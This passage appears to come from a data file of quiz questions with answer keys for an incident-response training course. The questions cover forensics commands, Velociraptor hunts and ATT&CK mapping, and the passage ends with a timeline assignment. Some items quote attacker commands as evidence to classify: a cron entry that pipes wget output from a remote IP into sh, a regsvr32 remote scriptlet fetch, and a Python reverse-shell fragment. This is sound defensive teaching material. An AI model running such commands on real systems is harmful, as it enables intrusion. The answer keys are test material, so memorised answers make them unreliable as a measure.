        { q: 'Which command lists all unsigned executables under C:\\Users, recursively?', options: ['tcpvcon -a -c C:\\Users', 'sigcheck64 -u -e -s C:\\Users', 'procmon /Quiet /Minimized C:\\Users', 'autorunsc64 -m C:\\Users'], answer: 1, explain: 'Sigcheck with -e (executables), -s (recurse) and -u (unsigned only) does this. tcpvcon lists network connections and Procmon records activity; neither checks signatures of files at rest.' },
        { q: 'An analyst wants every user\'s bash history from 40 Linux servers in one result set. Which Velociraptor approach fits BEST?', options: ['A collection of Linux.Sys.BashHistory on each server, one at a time', 'A hunt with Linux.Sys.BashHistory scoped to the Linux servers', 'A hunt with Windows.System.Pslist', 'An offline collector on the Velociraptor server'], answer: 1, explain: 'A hunt runs the artifact across all matching clients and returns one combined result. Forty separate collections would work but waste time; Pslist is a Windows process artifact.' },
        { q: 'A stacking query over 900 hosts shows a process path that exists on only 2 hosts. What should the analyst conclude?', options: ['It is malicious and both hosts must be isolated', 'It is rare and needs review; rare is not the same as malicious', 'It is benign because it exists on more than one host', 'The hunt failed on the other 898 hosts'], answer: 1, explain: 'Stacking surfaces outliers for review. One team\'s niche tool is rare and benign; an attacker on every host is common and malicious. Judge each outlier on its evidence.' },
        { q: 'The SOC has found persistence on 3 of an estimated 6 compromised hosts. The attacker still has live access. What should the incident lead do NEXT?', options: ['Remove the 3 known mechanisms immediately so the attacker loses those footholds', 'Continue read-only scoping and plan a coordinated removal across all hosts', 'Reset adm_jsmith now and investigate the remaining hosts after the reset', 'Email the affected users to ask what they clicked before the compromise'], answer: 1, explain: 'Removing partial footholds teaches the attacker what you can see and pushes them to the ones you have not found. Finish scoping quietly, then evict everywhere at once. Immediate action is justified only if data is actively leaving or destructive activity starts.' },
        { q: 'Which action is LEAST likely to alert an attacker that the SOC is investigating?', options: ['Isolating one infected laptop with EDR', 'Browsing to the attacker\'s C2 domain from a SOC workstation', 'Running a read-only Velociraptor hunt with CPU limits', 'Deleting a malicious cron file on one server'], answer: 2, explain: 'A read-only hunt changes nothing on the hosts and looks like routine agent activity. The other choices either break the attacker\'s access or show up in the attacker\'s own server logs.' },
        { q: 'On a Linux server, which command shows established TCP connections together with the owning process and PID?', options: ['ss -tnp', 'last -w', 'lastlog', 'journalctl -p err'], answer: 0, explain: 'ss -tnp lists TCP connections numerically with the process. last and lastlog read logon records, and journalctl -p err shows error messages.' },
        { q: 'A Linux audit record shows auid=mreyes uid=root comm=useradd. Who should the ticket name as responsible for the account creation?', options: ['root', 'The session that logged on as mreyes', 'The useradd binary', 'Nobody; auditd cannot attribute actions'], answer: 1, explain: 'auid is the login UID and survives sudo and su, so it identifies the logged-on session behind the root action. Whether mreyes herself or someone using her credentials did it is the next question to answer.' },
        { q: 'Which file does the lastb command read?', options: ['/var/log/wtmp', '/var/log/btmp', '/var/log/lastlog', '/etc/shadow'], answer: 1, explain: 'lastb reads btmp, the record of failed logon attempts. last reads wtmp (sessions) and lastlog reads lastlog (most recent logon per account).' },
        { q: 'An analyst suspects persistence through a systemd timer. Which command lists every timer with its next and last run?', options: ['crontab -l -u root', 'systemctl list-timers --all', 'ps auxf | grep timer', 'ls -la /etc/cron.d /etc/cron.daily'], answer: 1, explain: 'systemctl list-timers --all lists all timers, the unit each activates, and their schedule. Then read the matching service unit to see what it runs.' },
        { q: 'A file in /etc/cron.d contains: 0 * * * * root wget -qO- http://203.0.113.59/u | sh. Which ATT&CK technique BEST fits this persistence?', options: ['T1053.003 Scheduled Task/Job: Cron', 'T1053.005 Scheduled Task/Job: Scheduled Task', 'T1543.002 Create or Modify System Process: Systemd Service', 'T1136.001 Create Account: Local Account'], answer: 0, explain: 'A cron entry is T1053.003. T1053.005 is the Windows scheduled task sub-technique, and T1543.002 is a systemd service.' },
        { q: 'ps auxf shows: apache 2214 ... \\_ sh -c python3 -c \'import socket,subprocess...\'. The server runs a public PHP application. What is the MOST likely cause?', options: ['A routine log rotation job that compresses the Apache logs with a Python helper', 'A web shell or exploited web application running commands as the web server user', 'An administrator\'s SSH session that was started from the apache account by mistake', 'A kernel update script that the package manager runs under the web server user'], answer: 1, explain: 'The web server account spawning a shell that starts a Python socket program is a reverse shell launched through the web application (T1505.003 if a web shell was planted).' },
        { q: 'Which Windows Security event records the creation of a scheduled task when object access auditing is enabled?', options: ['4624', '4698', '4720', '7045'], answer: 1, explain: '4698 is "A scheduled task was created". 4624 is a logon, 4720 a user account creation, and 7045 a service install in the System log.' },
        { q: 'EDR shows: regsvr32.exe /s /n /u /i:http://203.0.113.59/x.sct scrobj.dll, parent WINWORD.EXE. Which technique is this?', options: ['T1218.010 System Binary Proxy Execution: Regsvr32', 'T1218.011 System Binary Proxy Execution: Rundll32', 'T1197 BITS Jobs', 'T1546.015 Component Object Model Hijacking'], answer: 0, explain: 'regsvr32 with /i:URL and scrobj.dll fetches and runs a remote scriptlet, a well-known proxy execution pattern (T1218.010). Word as the parent points to a malicious document.' },
        { q: 'A process list shows lsass.exe running from C:\\Windows\\Temp\\lsass.exe with explorer.exe as its parent. Which statement is MOST accurate?', options: ['It is the real LSASS process, moved to Temp by a recent Windows cumulative update', 'It is masquerading: the real lsass.exe runs from System32 with wininit.exe as its parent', 'It is a signed LOLBin being abused, because every lsass.exe is signed by Microsoft', 'It is normal on domain controllers, which run a second LSASS copy to issue Kerberos tickets'], answer: 1, explain: 'There is one real lsass.exe, in System32, started by wininit.exe. A copy elsewhere with a user-session parent is malware using a trusted name (T1036).' },
        { q: 'Which evidence MOST strongly indicates COM hijacking on a workstation?', options: ['A per-user CLSID registration with no HKLM counterpart, pointing to OneDrive\'s folder', 'A per-user InprocServer32 for a CLSID that also exists in HKLM, pointing to a DLL in AppData', 'A CLSID registration in HKLM whose InprocServer32 points to a signed DLL in System32', 'A scheduled task that runs at each logon and loads a signed DLL through rundll32 from Program Files'], answer: 1, explain: 'An HKCU registration only matters for hijacking when it overrides an existing HKLM CLSID, because that is what redirects a trusted program to a new DLL. Per-user apps like OneDrive register their own CLSIDs under HKCU legitimately.' },
        { q: 'Why might an incident responder collect a triage package instead of a full disk image from 30 hosts?', options: ['Triage packages are legally required for incident evidence, while full disk images are not accepted in court', 'A triage package gathers the most valuable artifacts in minutes, so many hosts can be preserved quickly', 'Full disk images cannot be hashed, so their integrity cannot be proven to a court later', 'Triage packages include a full memory image by default, which disk images always leave out'], answer: 1, explain: 'A triage package (event logs, registry hives, prefetch, $MFT, task files, the WMI repository) is small and fast to collect, which makes it practical across many hosts. Full images still have their place for deep analysis of a few key systems.' }
      ] },
      submit: {
        prompt: 'Portfolio: Endpoint investigation timeline. Choose one of this week\'s intrusions: the KST-ENG-WS-007 intrusion and its spread (Monday and Tuesday evidence) or the KST-WEB-01 intrusion (Wednesday evidence). Build a timeline of at least 15 entries in a table with columns for UTC time, CST time, host, evidence source (log, artifact or tool), what happened, and ATT&CK technique ID. Then add the four backup persistence mechanisms from today with their planting times in UTC, and explain in a short paragraph what the timing pattern tells you about the attacker. Finish with a scope statement (affected hosts and accounts) and three prioritized recommendations for the Friday containment.',
        minWords: 300,
        rubric: ['At least 15 timeline entries, correctly ordered, each with both time zones', 'Every entry cites a specific evidence source from this week\'s data', 'ATT&CK IDs are correct for each entry', 'The four backup mechanisms are included with correct UTC times and the 02:51-03:13 UTC pattern is interpreted', 'Scope statement and recommendations are specific, prioritized and support coordinated containment'],
        portfolio: true
      }
    }
  ]
});
